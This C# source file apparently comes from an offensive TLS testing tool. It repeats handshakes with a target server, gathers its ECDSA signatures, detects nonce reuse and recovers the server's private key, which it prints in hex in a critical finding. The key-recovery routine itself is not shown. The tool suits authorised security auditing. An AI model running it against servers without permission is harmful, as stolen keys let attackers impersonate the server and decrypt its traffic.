using System;
using System.Collections.Generic;

namespace probe.Core.Offensive
{
    /// <summary>Result of a cross-connection ECDSA nonce-reuse check.</summary>
    public sealed class NonceReuseResult
    {
        /// <summary>Number of ECDSA CertificateVerify signatures collected across the handshakes.</summary>
        public int SignaturesCollected { get; set; }
        /// <summary>True when two signatures shared an r value (nonce reuse) and the key was recovered.</summary>
        public bool NonceReuseDetected { get; set; }
        /// <summary>The recovered private key (big-endian, curve-order sized), when reuse was detected.</summary>
        public byte[]? RecoveredPrivateKey { get; set; }
        public List<VulnerabilityFinding> Findings { get; set; } = new();
        public string ErrorMessage { get; set; } = string.Empty;
    }

    /// <summary>
    /// Collects the server's ECDSA CertificateVerify signatures across many handshakes and checks
    /// for nonce reuse (duplicate r). If two signatures share r, the private key is recovered
    /// directly (RFC 8446 4.2.3 DER signatures, see EcdsaNonceReuse).
    /// </summary>
    public static class NonceReuseChecker
    {
        public static NonceReuseResult Check(string host, int port, int handshakeCount = 32, int timeoutMs = 15000)
        {
            var result = new NonceReuseResult();
            try
            {
                var signatures = new List<EcdsaSignature>();
                for (int i = 0; i < handshakeCount; i++)
                {
                    TlsHandshakeResult handshake = TlsEngine.PerformHandshake(
                        host, port, TlsProfilePresets.CreateGreasedPaddedBrowserProfile(host), timeoutMs);
                    if (handshake.ServerEcdsaSignature is { } signature)
                    {
                        signatures.Add(signature);
                    }
                }

                result.SignaturesCollected = signatures.Count;

                byte[]? key = EcdsaNonceReuse.DetectNonceReuse(signatures);
                result.NonceReuseDetected = key is not null;
                result.RecoveredPrivateKey = key;

                if (key is not null)
                {
                    result.Findings.Add(new VulnerabilityFinding
                    {
                        Name = "ECDSA nonce reuse",
                        Severity = "Critical",
                        Description = "Server reused an ECDSA nonce across two CertificateVerify signatures, allowing the private key to be recovered.",
                        Evidence = $"Recovered private key: {Convert.ToHexString(key)}"
                    });
                }
            }
            catch (Exception ex)
            {
                result.ErrorMessage = ex.Message;
            }

            return result;
        }
    }
}
